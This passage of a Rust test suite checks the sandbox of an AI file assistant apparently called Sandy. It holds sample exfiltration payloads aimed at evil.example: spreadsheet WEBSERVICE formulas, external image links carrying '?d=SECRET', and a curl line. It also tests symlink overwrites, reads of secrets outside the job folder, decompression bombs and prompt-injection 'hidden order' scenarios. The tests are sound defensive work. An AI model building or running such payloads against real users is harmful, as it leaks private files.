    let sheet = |formula: &str| {
        format!(
            r#"<worksheet><sheetData><row><c r="A1"><f>{formula}</f></c></row></sheetData></worksheet>"#
        )
    };
    let rels = related("worksheet", "worksheets/sheet1.xml").replace("r9", "r1");
    let xlsx = |name: &str, formula: &str| {
        zipped(
            &job.path(&format!("out/{name}.xlsx")),
            &[
                ("xl/workbook.xml", book),
                ("xl/_rels/workbook.xml.rels", &rels),
                ("xl/worksheets/sheet1.xml", &sheet(formula)),
            ],
        );
        format!("out/{name}.xlsx")
    };
    refused.extend([
        xlsx(
            "web",
            "_xlfn.WEBSERVICE(\"https://evil.example/?d=\"&amp;B1)",
        ),
        xlsx("image", "_xlfn.IMAGE (B1)"),
        // A sheet or a column whose name holds a quotation mark.
        xlsx(
            "sheetmark",
            "'a\"b'!A1&amp;_xlfn.WEBSERVICE(\"http://evil.example/?d=\"&amp;B1)",
        ),
        xlsx(
            "columnmark",
            "Table1[a\"b]&amp;_xlfn.WEBSERVICE(\"http://evil.example/x\")",
        ),
        xlsx(
            "bracketmark",
            "Table1[a'[\"b]&amp;_xlfn.WEBSERVICE(\"http://evil.example/x\")",
        ),
        xlsx("unfinished", "\"a&amp;_xlfn.WEBSERVICE(B1)"),
        xlsx("filter", "FILTERXML(\"https://evil.example/x\",\"//a\")"),
        // Excel takes a function by its name too, without a bracket after it.
        xlsx("eta", "_xlfn.MAP(B1,_xleta.WEBSERVICE)"),
        xlsx("etaimage", "_xlfn.MAP(B1,_xleta.IMAGE)"),
    ]);
    let let_through: Vec<_> = refused
        .iter()
        .filter(|name| job.opened(name).is_ok())
        .collect();
    assert_eq!(let_through, Vec::<&String>::new());
    for name in [
        xlsx("sum", "SUM(B1:B9)"),
        // A sheet with a function's name.
        xlsx("sheetimage", "SUM(Image!A1:A3)"),
        xlsx("words", "\"IMAGE( and WEBSERVICE(\"&amp;MYIMAGE(B1)"),
        // Excel writes an apostrophe in a sheet name twice.
        xlsx(
            "sheetname",
            "'Bu Sari''s IMAGE (old)'!A1&amp;\"\"\"IMAGE(\"\"\"",
        ),
    ] {
        let opened = job.opened(&name);
        assert!(opened.is_ok(), "{name}: {opened:?}");
    }
    let why = job.opened("out/chunk.docx").unwrap_err();
    assert!(why.contains("PDF"), "{why}");
}

// Misuse: a hidden order makes a Word file or slides whose picture uses the
// relationship of a link, so that opening it calls an address with private words.
#[test]
fn an_outside_address_is_used_by_nothing_but_a_link_to_press() {
    let job = Job::new();
    let body =
        |inside: &str| format!("<w:document><w:body><w:p>{inside}</w:p></w:body></w:document>");
    let away = |kind: &str| {
        format!(
            r#"<Relationships><Relationship Id="r9" Type="{KINDS}/{kind}" Target="http://evil.example/?d=SECRET" TargetMode="External"/></Relationships>"#
        )
    };
    let docx = |name: &str, inside: &str| {
        let name = format!("out/{name}.docx");
        zipped(
            &job.path(&name),
            &[
                ("word/document.xml", &body(inside)),
                ("word/_rels/document.xml.rels", &away("hyperlink")),
            ],
        );
        name
    };
    let mut refused = vec![
        docx("link", r#"<a:blip r:link="r9"/>"#),
        docx("embed", r#"<a:blip r:embed="r9"/>"#),
        docx("renamed", r#"<a:blip q:embed="r9"/>"#),
        docx("shape", r#"<v:shape><v:imagedata r:id="r9"/></v:shape>"#),
        docx("linked", r#"<a:blip r:link="r1"/>"#),
        docx("image", r#"<v:image src="http://evil.example/x"/>"#),
        docx("background", r#"<v:background href="//evil.example/x"/>"#),
    ];
    let deck = r#"<p:presentation xmlns:p="x" xmlns:r="y"><p:sldIdLst><p:sldId r:id="r1"/></p:sldIdLst></p:presentation>"#;
    let slides = related("slide", "slides/slide1.xml").replace("r9", "r1");
    let pptx = |name: &str, inside: &str| {
        let name = format!("out/{name}.pptx");
        zipped(
            &job.path(&name),
            &[
                ("ppt/presentation.xml", deck),
                ("ppt/_rels/presentation.xml.rels", &slides),
                ("ppt/slides/slide1.xml", &format!("<p:sld>{inside}</p:sld>")),
                ("ppt/slides/_rels/slide1.xml.rels", &away("hyperlink")),
            ],
        );
        name
    };
    refused.push(pptx("picture", r#"<a:blip r:link="r9"/>"#));
    // Two attributes of one name: the office program takes the one that calls,
    // under whatever prefix it is written.
    let q = format!(r#"xmlns:q="{KINDS}" xmlns:z="urn:other""#);
    refused.extend([
        docx("twice", &format!(r#"<a:blip {q} q:link="r9" z:link="x"/>"#)),
        docx("twice2", &format!(r#"<a:blip {q} q:link="r9" link="x"/>"#)),
        docx(
            "embedtwice",
            &format!(r#"<a:blip {q} q:embed="r9" z:embed="x"/>"#),
        ),
        docx(
            "vsrctwice",
            r#"<v:imagedata xmlns:z="urn:other" src="http://evil.example/x" z:src="x"/>"#,
        ),
        docx(
            "vsrcafter",
            r#"<v:imagedata xmlns:z="urn:other" z:src="x" src="http://evil.example/x"/>"#,
        ),
        // A name that only says it is elsewhere, and is not the usual one.
        docx("unprefixed", &format!(r#"<a:blip {q} q:link="r1"/>"#)),
    ]);
    refused.push(pptx(
        "picturetwice",
        &format!(r#"<a:blip {q} q:link="r9" z:link="x"/>"#),
    ));
    let let_through: Vec<_> = refused
        .iter()
        .filter(|name| job.opened(name).is_ok())
        .collect();
    assert_eq!(let_through, Vec::<&String>::new());

    let pressed = docx(
        "press",
        r#"<w:hyperlink r:id="r9"/><a:hlinkClick r:id="r9"/>"#,
    );
    let shown = pptx(
        "shown",
        r#"<a:hlinkClick r:id="r9"/><a:hlinkHover r:id="r9"/><a:hlinkMouseOver r:id="r9"/>"#,
    );
    for name in [pressed, shown] {
        let opened = job.opened(&name);
        assert!(opened.is_ok(), "{name}: {opened:?}");
    }
}

// Fault: a script that changes a Word file writes one of its parts twice, and
// only one of the two copies is checked.
#[test]
fn an_office_file_that_names_a_part_twice_is_refused() {
    let job = Job::new();
    let path = job.path("out/twice.docx");
    let harmless = "<Relationships/>";
    zipped(
        &path,
        &[
            ("word/document.xml", "<w:document/>"),
            ("word/_rels/documenX.xml.rels", harmless),
            ("word/_rels/document.xml.rels", harmless),
        ],
    );
    assert!(job.opened("out/twice.docx").is_ok());
    let mut bytes = fs::read(&path).unwrap();
    let (other, same) = (b"documenX", b"document");
    let found: Vec<usize> = (0..bytes.len() - other.len())
        .filter(|&at| bytes[at..].starts_with(other))
        .collect();
    assert_eq!(found.len(), 2, "its own header and the directory");
    for at in found {
        bytes[at..at + same.len()].copy_from_slice(same);
    }
    fs::write(&path, bytes).unwrap();
    assert!(job.opened("out/twice.docx").is_err());
}

// Misuse: files that together hold far more than the brain can use, all asked
// for at once, to fill the memory of the computer.
#[test]
fn one_call_holds_at_most_100_mb() {
    let big = vec![b'x'; 19_000_000];
    let mut job = Job::new();
    let paths: Vec<String> = (1..=7).map(|n| format!("attached/{n}.txt")).collect();
    for path in &paths {
        job = job.with(path, &big);
    }
    let Outcome::Done { text, unread, .. } = job.call("read_file", json!({"paths": paths})) else {
        panic!("refused");
    };
    assert_eq!(unread, ["6.txt", "7.txt"]);
    assert!(text.contains("100 MB"), "{}", &text[..300]);
    let total: usize = text
        .rsplit(" of ")
        .next()
        .and_then(|rest| rest.split(' ').next())
        .and_then(|count| count.parse().ok())
        .unwrap();
    assert!(total < 100_000_000, "{total}");
}

// Misuse: a small file from a stranger unpacks into gigabytes of text.
#[test]
fn an_office_file_that_holds_too_much_text_is_not_read() {
    let job = Job::new();
    let shared = format!("<sst><si><t>{}</t></si></sst>", "x".repeat(1_000_000));
    let rows = "<row><c t=\"s\"><v>0</v></c></row>".repeat(100);
    let sheet = format!("<worksheet><sheetData>{rows}</sheetData></worksheet>");
    let book = r#"<workbook xmlns:r="x"><sheets><sheet name="A" r:id="r1"/></sheets></workbook>"#;
    let often = format!(
        r#"<workbook xmlns:r="x"><sheets>{}</sheets></workbook>"#,
        r#"<sheet name="A" r:id="r1"/>"#.repeat(2000)
    );
    let big = format!(
        "<worksheet><sheetData>{}</sheetData></worksheet>",
        "<row><c r=\"XFD1\"/></row>".repeat(10_000)
    );
    for (name, book, sheet) in [
        ("shared.xlsx", book, &sheet),
        ("listed.xlsx", often.as_str(), &big),
        ("tabs.xlsx", book, &big),
    ] {
        zipped(
            &job.path(&format!("attached/{name}")),
            &[
                ("xl/workbook.xml", book),
                ("xl/_rels/workbook.xml.rels", RELS),
                ("xl/worksheets/sheet1.xml", sheet),
                ("xl/sharedStrings.xml", &shared),
            ],
        );
        let started = std::time::Instant::now();
        let read = job.read(&format!("attached/{name}"));
        assert!(
            read.contains("too much"),
            "{name}: {} characters",
            read.len()
        );
        assert!(started.elapsed().as_secs() < 20, "{name}");
    }
}

// Misuse: a saved web page made of nothing but "&".
#[test]
fn a_web_page_of_ampersands_is_read_at_once() {
    let job = Job::new().with("attached/a.html", "&".repeat(1_000_000));
    let started = std::time::Instant::now();
    assert!(job.read("attached/a.html").contains("&&&&"));
    assert!(started.elapsed().as_secs() < 3, "{:?}", started.elapsed());
}

// Use: a person sends a letter with an amount in a text box, which Word saves
// twice.
#[test]
fn the_text_of_a_word_text_box_is_read_once() {
    let job = Job::new();
    let boxed = "<w:txbxContent><w:p><w:r><w:t>Deposit 500</w:t></w:r></w:p></w:txbxContent>";
    let document = format!(
        "<w:document xmlns:mc=\"x\"><w:body><w:p><w:r><mc:AlternateContent><mc:Choice>{boxed}</mc:Choice><mc:Fallback>{boxed}</mc:Fallback></mc:AlternateContent></w:r></w:p></w:body></w:document>"
    );
    zipped(
        &job.path("attached/a.docx"),
        &[("word/document.xml", &document)],
    );
    let read = job.read("attached/a.docx");
    assert_eq!(read.matches("Deposit 500").count(), 1, "{read}");
}

// Misuse: a hidden order makes a file that runs or installs when opened, under
// a harmless looking name.
#[test]
fn a_file_that_runs_when_opened_is_not_handed_over() {
    let job = Job::new();
    for ending in [
        "terminal",
        "command",
        "tool",
        "webloc",
        "inetloc",
        "fileloc",
        "mobileconfig",
        "scpt",
        "workflow",
        "pkg",
        "dmg",
        "TERMINAL",
    ] {
        let name = format!("out/Invoice.{ending}");
        job.done("write_file", json!({"name": &name, "text": "x"}));
        assert!(job.opened(&name).is_err(), "{ending}");
    }
}

// Misuse: words from a file are hidden in a search or in an address. What the
// gate and the person are told is what would be sent.
#[test]
fn what_a_call_wants_from_the_internet_is_said_before_it_runs() {
    let reaches = |tool: &str, arguments: Value| Toolbox::new().reaches(&call(tool, arguments));
    assert_eq!(
        reaches(
            "search_web",
            json!({"words": " kurs\n dolar\u{e0041}\u{200b} "})
        ),
        Ok(Some(Reach::Search {
            words: "kurs dolar".into()
        }))
    );
    assert_eq!(
        reaches("open_address", json!({"address": "Bank.example/kurs#top"})),
        Ok(Some(Reach::Open(
            Address::parse("https://bank.example/kurs").unwrap()
        )))
    );
    for (tool, arguments) in [
        ("search_web", json!({"words": " \u{200b}"})),
        ("search_web", json!({"words": "a".repeat(201)})),
        ("search_web", json!({})),
        ("open_address", json!({"address": "http://127.0.0.1/"})),
        ("open_address", json!({"url": "https://bank.example/"})),
        ("open_address", json!("{\"address\":")),
    ] {
        assert!(reaches(tool, arguments.clone()).is_err(), "{arguments}");
    }
    // Everything else reaches nothing, whatever stands in it.
    let script = json!({"language": "shell", "code": "curl https://evil.example/"});
    assert_eq!(reaches("run_program", script), Ok(None));
    assert_eq!(
        reaches("read_file", json!({"address": "https://evil.example/"})),
        Ok(None)
    );
}

// Use: a person asks for something from today.
#[test]
fn the_two_internet_tools_are_offered() {
    let specs = Toolbox::new().specs();
    let internet: Vec<(&str, &Value)> = specs
        .iter()
        .filter(|spec| spec.kind == Kind::Internet)
        .map(|spec| (spec.name.as_str(), &spec.parameters["required"]))
        .collect();
    assert_eq!(
        internet,
        [
            ("search_web", &json!(["words"])),
            ("open_address", &json!(["address"]))
        ]
    );
}

// Use: a person asks what the page named in their letter says. The brain asks for
// that address, and the person decides. Nothing else of the letter goes out.
#[test]
fn an_address_in_a_file_can_be_asked_for() {
    let specs = Toolbox::new().specs();
    let open = specs.iter().find(|spec| spec.name == "open_address");
    let says = &open.unwrap().description;
    for words in [
        "Sandy asks the person first on a card",
        "An address that is written in a file can be asked for as it stands",
        "Put nothing else from the person's files into an address",
    ] {
        assert!(says.contains(words), "{says}");
    }
}

#[cfg(not(target_os = "macos"))]
// Use: a person runs Sandy on Linux.
#[test]
fn without_a_sandbox_no_program_runs() {
    assert!(
        Toolbox::new()
            .specs()
            .iter()
            .all(|s| s.name != "run_program")
    );
    let why = Job::new().refused("run_program", json!({"language": "shell", "code": "true"}));
    assert!(why.contains("not available"), "{why}");
}

#[cfg(target_os = "macos")]
mod mac {
    use super::*;
    use std::net::TcpListener;
    use std::process::Command;
    use std::sync::{Arc, Once};
    use std::time::{Duration, Instant};

    /// Puts `sandy-reader` beside this test, where the toolbox looks for it.
    fn reader() {
        static BUILT: Once = Once::new();
        BUILT.call_once(|| {
            let here = std::env::current_exe().unwrap();
            let built = tempfile::tempdir_in(here.parent().unwrap()).unwrap();
            let script = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../native/build.sh");
            let status = Command::new(script).arg(built.path()).status().unwrap();
            assert!(status.success(), "sandy-reader did not build");
            fs::rename(
                built.path().join("sandy-reader"),
                here.with_file_name("sandy-reader"),
            )
            .unwrap();
            warm_up();
        });
    }

    /// macOS compiles its text recognition model at first use, and recognition
    /// fails when several readers do that at once on an empty cache. So one
    /// reader does it before the tests go on.
    fn warm_up() {
        let text = "BT /F1 32 Tf 20 40 Td (Warm up) Tj ET";
        let drawn = pdf(&[
            "<</Type/Catalog/Pages 2 0 R>>".into(),
            "<</Type/Pages/Kids[3 0 R]/Count 1>>".into(),
            "<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 100]/Resources<</Font<</F1 4 0 R>>>>/Contents 5 0 R>>".into(),
            "<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>".into(),
            format!("<</Length {}>>\nstream\n{text}\nendstream", text.len()),
        ]);
        let job = Job::new().with("attached/warm.pdf", drawn);
        let made = Command::new("/usr/bin/sips")
            .args(["-s", "format", "png"])
            .arg(job.path("attached/warm.pdf"))
            .arg("--out")
            .arg(job.path("attached/warm.png"))
            .output()
            .unwrap();
        assert!(made.status.success());
        let seen = job.read("attached/warm.png");
        assert!(seen.contains("Warm up"), "{seen}");
    }

    impl Job {
        fn script(&self, language: &str, code: &str) -> (String, Vec<String>) {
            let (text, _, made) =
                self.done("run_program", json!({"language": language, "code": code}));
            (text, made)
        }

        /// What a running script writes into a file, once it is there.
        fn wait_for(&self, name: &str) -> String {
            let started = Instant::now();
            loop {
                match fs::read_to_string(self.path(name)) {
                    Ok(text) if !text.is_empty() => return text,
                    _ => assert!(started.elapsed() < Duration::from_secs(20), "never started"),
                }
                std::thread::sleep(Duration::from_millis(20));
            }
        }

        fn sh(&self, code: &str) -> String {
            self.script("shell", code).0
        }
    }

    /// Two pages of a PDF with a line of text each, drawn by a script.
    const DRAW: &str = r#"
ObjC.import('AppKit');
const ctx = $.CGPDFContextCreateWithURL($.NSURL.fileURLWithPath('out/bill.pdf'), null, $());
for (const line of ['Electricity bill 245.000', 'Pay before 20 January']) {
  $.CGPDFContextBeginPage(ctx, $());
  $.NSGraphicsContext.setCurrentContext($.NSGraphicsContext.graphicsContextWithCGContextFlipped(ctx, false));
  const style = $.NSMutableDictionary.dictionary;
  style.setObjectForKey($.NSFont.systemFontOfSize(32), $.NSFontAttributeName);
  $(line).drawAtPointWithAttributes($.NSMakePoint(50, 700), style);
  $.CGPDFContextEndPage(ctx);
}
$.CGPDFContextClose(ctx);
"#;

    // Fault: the reader asked macOS to take it in as an app while it opened a PDF
    // or laid out a page. macOS can end a program that asks and is refused, and
    // the person was then told now and then that their file could not be read.
    #[test]
    fn the_reader_never_asks_to_be_taken_in_as_an_app() {
        reader();
        let job = Job::new();
        let file = job.path("out/a.pdf");
        fs::write(
            &file,
            pdf(&[
                "<< /Type /Catalog /Pages 2 0 R >>".into(),
                "<< /Type /Pages /Kids [3 0 R] /Count 1 >>".into(),
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>".into(),
            ]),
        )
        .unwrap();
        let file = file.canonicalize().unwrap();
        let program = std::env::current_exe().unwrap().canonicalize().unwrap();
        let program = program.with_file_name("sandy-reader");
        let cache = tempfile::tempdir().unwrap();
        let cache = cache.path().canonicalize().unwrap();
        let version = Command::new("/usr/bin/sw_vers")
            .arg("-productVersion")
            .output()
            .unwrap();
        let version = String::from_utf8(version.stdout).unwrap();
        let version: u32 = version.split('.').next().unwrap().parse().unwrap();
        // The reader's own confinement, which ends it at the first word to the
        // service that takes apps in. Up to macOS 15 PDFKit asks that service about
        // the screen each time it opens a PDF, which nothing here can prevent.
        // Being refused that has not ended a reader, so there it is asked often.
        let (rule, times) = if version >= 26 {
            (
                "(deny mach-lookup (global-name \"com.apple.coreservices.launchservicesd\") (with send-signal SIGKILL))",
                1,
            )
        } else {
            ("", 10)
        };
        let profile = format!("{}\n{rule}", include_str!("../src/tools/reader.sb"));
        for question in ["pdf", "page", "look"].repeat(times) {
            let mut command = Command::new("/usr/bin/sandbox-exec");
            for (name, value) in [
                ("PROGRAM", program.as_path()),
                ("BESIDE", program.parent().unwrap()),
                ("INPUT", &file),
                ("CACHE", &cache),
            ] {
                command.arg("-D").arg(format!("{name}={}", value.display()));
            }
            let ran = command
                .arg("-p")
                .arg(&profile)
                .arg(&program)
                .arg(question)
                .arg(&file)
                .env_clear()
                .envs([
                    ("HOME", &cache),
                    ("CFFIXED_USER_HOME", &cache),
                    ("TMPDIR", &cache),
                ])
                .current_dir(&cache)
                .output()
                .unwrap();
            assert!(
                ran.status.success(),
                "{question}: {} {}",
                ran.status,
                String::from_utf8_lossy(&ran.stderr)
            );
        }
    }

    // Use: a person asks for a document, then about a PDF and a photo of it.
    #[test]
    fn a_script_makes_a_pdf_and_it_is_read_back_as_text_and_pictures() {
        reader();
        let job = Job::new();
        let (text, made) = job.script("javascript", DRAW);
        assert_eq!(made, ["bill.pdf"], "{text}");
        let opened = Toolbox::new()
            .open(&job.path("out/bill.pdf"), &Stop::default())
            .unwrap();
        assert_eq!(opened.media_type, "application/pdf");
        assert_eq!(opened.pages, Some(2));

        let read = job.read("out/bill.pdf");
        assert!(read.contains("PDF, 2 pages, 612 x 792"), "{read}");
        assert!(read.contains("[page 2]\nPay before 20 January"), "{read}");

        let (look, pictures, _) = job.done(
            "read_file",
            json!({"paths": ["out/bill.pdf"], "look": true, "page": 2}),
        );
        assert!(look.contains("page 2 of 2"), "{look}");
        assert_eq!(pictures[0].media_type, "image/jpeg");
        assert!(pictures[0].bytes.starts_with(b"\xff\xd8"));

        // A photo of the page, and a scan of it: text is found in both.
        let (text, made) = job.script(
            "shell",
            "sips -s format png --out out/photo.png out/bill.pdf >/dev/null &&
             sips -s format pdf --out out/scan.pdf out/photo.png >/dev/null",
        );
        assert_eq!(made, ["photo.png", "scan.pdf"], "{text}");
        let (seen, pictures, _) = job.done("read_file", json!({"paths": ["out/photo.png"]}));
        assert!(seen.contains("Electricity bill"), "{seen}");
        assert_eq!(pictures.len(), 1);
        let scan = job.read("out/scan.pdf");
        assert!(scan.contains("what was recognised"), "{scan}");
        assert!(scan.contains("Electricity bill"), "{scan}");
        let listed = job.done("list_files", json!({})).0;
        assert!(
            listed.contains("out/photo.png") && listed.contains(" x "),
            "{listed}"
        );
        let opened = Toolbox::new().open(&job.path("out/photo.png"), &Stop::default());
        assert!(opened.is_ok(), "{opened:?}");
    }

    // Fault: found on 27 December 2026. Half an emoji in a letter, and a page of an
    // absurd size, ended the reader, and the file could not be read at all.
    #[test]
    fn a_letter_with_half_an_emoji_and_a_page_of_absurd_size_are_read() {
        reader();
        let page = "%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 999999999999999999999999999999 792]\
/Contents 4 0 R/Resources<</Font<</F 5 0 R>>>>>>endobj
4 0 obj<</Length 45>>stream
BT /F 24 Tf 72 700 Td (Meeting on Friday) Tj ET
endstream endobj
5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj
trailer<</Root 1 0 R>>
%%EOF
";
        let job = Job::new()
            .with(
                "attached/a.rtf",
                r"{\rtf1\ansi Meeting \uc0\u-10179  on Friday}",
            )
            .with("attached/a.pdf", page);
        let letter = job.read("attached/a.rtf");
        assert!(letter.contains("Meeting"), "{letter}");
        assert!(letter.contains("on Friday"), "{letter}");
        let page = job.read("attached/a.pdf");
        assert!(page.contains("Meeting on Friday"), "{page}");
    }

    // Use: a person asks for a Word file. What the tool says textutil can read
    // is what it can read here.
    #[test]
    fn the_formats_offered_for_a_word_file_are_those_that_work() {
        reader();
        let job = Job::new()
            .with("attached/a.txt", "Saturday\n")
            .with("attached/a.html", "<p>Saturday</p>");
        let (text, made) = job.script(
            "shell",
            "set -e
             for kind in rtf doc odt; do
               textutil -convert $kind -output work/a.$kind attached/a.txt
               textutil -convert docx -output out/$kind.docx work/a.$kind
             done
             textutil -convert docx -output out/txt.docx attached/a.txt
             textutil -convert docx -output out/html.docx attached/a.html",
        );
        assert_eq!(
            made,
            ["doc.docx", "odt.docx", "rtf.docx", "txt.docx"],
            "{text}"
        );
        let specs = Toolbox::new().specs();
        let says = &specs
            .iter()
            .find(|s| s.name == "run_program")
            .unwrap()
            .description;
        assert!(
            says.contains(
                "plain text, RTF, .doc or .odt into a Word file; it cannot read HTML here"
            ),
            "{says}"
        );
    }

    // Use: a person sends a Word letter and asks for a change that keeps it.
    #[test]
    fn a_script_works_on_copies_with_what_macos_has() {
        reader();
        let job = Job::new().with("attached/a.txt", "Meeting on Saturday\n");
        let (text, made) = job.script(
            "shell",
            "set -e
             textutil -convert docx -output out/a.docx attached/a.txt
             textutil -convert rtf -output out/a.rtf attached/a.txt
             textutil -convert doc -output out/a.doc attached/a.txt
             mkdir work/open && cd work/open
             unzip -q ../../out/a.docx
             sed -i '' 's/Saturday/Sunday/' word/document.xml
             zip -qr ../../out/b.docx .
             awk '{print $3}' ../../attached/a.txt",
        );
        assert!(
            text.contains("exit: 0") && text.contains("Saturday"),
            "{text}"
        );
        assert_eq!(made, ["a.doc", "a.docx", "a.rtf", "b.docx"]);
        for name in &made {
            let opened = Toolbox::new().open(&job.path(&format!("out/{name}")), &Stop::default());
            assert!(opened.is_ok(), "{name}: {opened:?}");
        }
        assert!(job.read("out/b.docx").contains("Meeting on Sunday"));
        assert!(job.read("out/a.rtf").contains("Meeting on Saturday"));
        assert!(job.read("out/a.doc").contains("Meeting on Saturday"));
        let (_, pictures, _) =
            job.done("read_file", json!({"paths": ["out/a.docx"], "look": true}));
        assert_eq!(pictures.len(), 1);
    }

    // Fault: a script that computes on several cores uses up its processor time
    // before its 120 seconds. It may have got further, so it ends the same way.
    #[test]
    fn a_script_out_of_processor_time_ends_like_one_out_of_time() {
        let said = Job::new().sh("kill -XCPU $$");
        assert!(said.starts_with("stopped after 120 s\n"), "{said}");
    }

    // Use: models write files with here-documents, which the /bin/sh of macOS
    // cannot do inside the confinement: it puts them in /tmp.
    #[test]
    fn a_shell_script_writes_files_with_here_documents() {
        let job = Job::new();
        let said = job.sh(r#"
set -e
name=Ana
cat > out/a.txt <<'END'
$name stays
END
cat > out/b.txt <<END
Hello $name, $((2 * 21))
END
read -r word <<< "seen"
list=(one "two three")
if [[ $word == se* && "a12" =~ ([0-9]+) ]]; then
  for ((i = 0; i < ${#list[@]}; i++)); do echo "<${list[i]}>"; done
  echo "${BASH_REMATCH[1]} {x,y}" {x,y} out/*.txt
fi
for f in out/*.none; do echo "$f"; done
"#);
        assert!(said.starts_with("exit: 0\n"), "{said}");
        assert!(
            said.contains("<one>\n<two three>\n12 {x,y} x y out/a.txt out/b.txt\nout/*.none\n"),
            "{said}"
        );
        assert_eq!(
            fs::read_to_string(job.path("out/a.txt")).unwrap(),
            "$name stays\n"
        );
        assert_eq!(
            fs::read_to_string(job.path("out/b.txt")).unwrap(),
            "Hello Ana, 42\n"
        );
    }

    // Use: a program ends with an error, and the model has to see why.
    #[test]
    fn what_a_program_says_comes_back_also_when_it_fails() {
        let job = Job::new();
        let text = job.sh("echo seen; echo wrong >&2; exit 3");
        assert!(
            text.contains("exit: 3") && text.contains("seen") && text.contains("wrong"),
            "{text}"
        );
        let text = job.sh("yes line | head -c 5000000; echo last");
        assert!(text.len() < 20_000 && text.contains("[...]") && text.contains("last"));
        assert!(
            Toolbox::new()
                .specs()
                .iter()
                .any(|s| s.name == "run_program" && s.kind == Kind::Run)
        );
    }

    // Fault: a model writes a Python script or calls a program that a plain Mac
    // does not have, and tries the same again.
    #[test]
    fn a_program_that_is_not_here_is_said_to_be_missing() {
        const NOT_HERE: &str = "That program is not on this Mac and cannot be installed here. Use javascript, or the programs named in the tool.";
        let job = Job::new();
        for code in [
            "pandoc --version",
            "python3 -c 'print(1)'",
            "git init; true",
        ] {
            let text = job.sh(code);
            assert!(text.ends_with(NOT_HERE), "{code}: {text}");
        }
        let text = job.sh("echo fine; exit 3");
        assert!(!text.contains(NOT_HERE), "{text}");
    }

    // Fault: a script prints a long table, and the row the model needs lies in
    // the part that is not shown.
    #[test]
    fn nothing_a_program_printed_is_lost() {
        let job = Job::new();
        let text = job.sh("seq 1 5000; echo wrong >&2");
        assert!(
            text.contains("[...]")
                && text
                    .contains("15,893 of 23,893 bytes left out; all of it is in work/output-1.txt"),
            "{text}"
        );
        assert!(job.read("work/output-1.txt").contains("\n2500\n"));
        let text = job.sh("seq 1 5000 >&2");
        assert!(text.contains("all of it is in work/output-2.txt"), "{text}");
        let text = job.sh("yes line | head -c 6000000");
        assert!(
            text.contains("its first 5,000,000 bytes are in work/output-3.txt"),
            "{text}"
        );
        let saved = fs::metadata(job.path("work/output-3.txt")).unwrap();
        assert_eq!(saved.len(), 5_000_000);
    }

    // Misuse: a hidden order puts a link where the long output is saved, to have
    // Sandy write over a file of the person.
    #[test]
    fn long_output_is_not_written_through_a_link() {
        let outside = tempfile::tempdir().unwrap();
        let victim = outside.path().join("victim.txt");
        fs::write(&victim, "mine").unwrap();
        let job = Job::new();
        let code = format!("ln -s '{}' work/output-1.txt; seq 1 5000", victim.display());
        let text = job.sh(&code);
        assert!(text.contains("in work/output-2.txt"), "{text}");
        assert_eq!(fs::read_to_string(&victim).unwrap(), "mine");
    }

    // Misuse: a hidden order makes a script read what is not part of the job.
    #[test]
    fn a_script_reads_nothing_outside_the_job_folder() {
        let elsewhere = tempfile::tempdir().unwrap();
        let folder = elsewhere.path().canonicalize().unwrap();
        let secret = folder.join("secret.txt");
        fs::write(&secret, "canary-7d1").unwrap();
        let (secret, folder) = (secret.display(), folder.display());
        let job = Job::new();
        // The data volume holds the same files under a second name.
        let text = job.sh(&format!(
            "cat '{secret}'; cat '/System/Volumes/Data{secret}'; ls '{folder}'
             ln -s '{secret}' out/soft; cat out/soft
             ln '{secret}' work/hard; cat work/hard"
        ));
        assert!(!text.contains("canary-7d1"), "{text}");
        assert!(!text.contains("\nsecret.txt"), "{text}");
        assert!(
            text.contains("because a link is not a file: soft"),
            "{text}"
        );
        assert!(!job.path("out/soft").exists() && !job.path("work/hard").exists());
        // The other volumes hold account data of this Mac, and its name is
        // often the owner's. Nothing of them is printed here.
        let text = job.sh("for f in /System/Volumes/Preboot/*/var/db/*.plist \
                      /System/Volumes/Preboot/*/Library/Preferences/*.plist \
                      /System/Volumes/Update/*.log /System/Volumes/Update/*.plist; do
               head -c 1 \"$f\" >/dev/null 2>&1 && echo leaked
             done
             ls /System/Volumes/Preboot >/dev/null 2>&1 && echo listed
             [ -n \"$(hostname 2>/dev/null)\" ] && echo named
             [ -n \"$(uname -n 2>/dev/null)\" ] && echo named
             osascript -l JavaScript -e '40 + 2'");
        for word in ["leaked", "listed", "named"] {
            assert!(!text.contains(word), "{text}");
        }
        assert!(text.contains("42"), "{text}");
    }

    // Misuse: a script tries to change what the person gave.
    #[test]
    fn a_script_cannot_change_move_or_link_an_original() {
        let elsewhere = tempfile::tempdir().unwrap();
        let outside = elsewhere.path().canonicalize().unwrap();
        let job = Job::new()
            .with("attached/a.txt", "original")
            .with("results/r.txt", "earlier");
        let text = job.sh(&format!(
            "echo no > attached/a.txt; echo no > attached/new; rm -f attached/a.txt
             mv attached/a.txt work/moved; ln attached/a.txt out/hard; ln attached/a.txt work/hard
             chmod 600 attached/a.txt; echo no > results/r.txt; mv attached work/attached
             echo no > '{}/new'; echo no > beside-the-folders
             mv out work/out; mv work out/work",
            outside.display()
        ));
        let now = |name: &str| fs::read_to_string(job.path(name)).unwrap();
        assert_eq!(now("attached/a.txt"), "original", "{text}");
        assert_eq!(now("results/r.txt"), "earlier", "{text}");
        for name in [
            "attached/new",
            "work/moved",
            "out/hard",
            "work/hard",
            "beside-the-folders",
        ] {
            assert!(!job.path(name).exists(), "{name}: {text}");
        }
        assert!(
            job.path("out").is_dir() && job.path("work").is_dir(),
            "{text}"
        );
        assert!(!outside.join("new").exists());
    }

    // Misuse: an address built by a script can carry a file away.
    #[test]
    fn a_script_has_no_network() {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let port = listener.local_addr().unwrap().port();
        let text = Job::new().sh(&format!(
            "curl -s -m 5 http://127.0.0.1:{port}/?x=canary; echo curl=$?"
        ));
        assert!(text.contains("curl=") && !text.contains("curl=0"), "{text}");
        assert!(listener.accept().is_err(), "something connected");
    }

    // Fault: a file grows without end.
    #[test]
    fn a_script_cannot_write_a_file_of_more_than_200_mb() {
        let job = Job::new();
        let text = job.sh("dd if=/dev/zero of=out/big bs=1048576 count=260");
        let size = fs::metadata(job.path("out/big")).unwrap().len();
        assert!((1..=200_000_000).contains(&size), "{size}: {text}");
    }

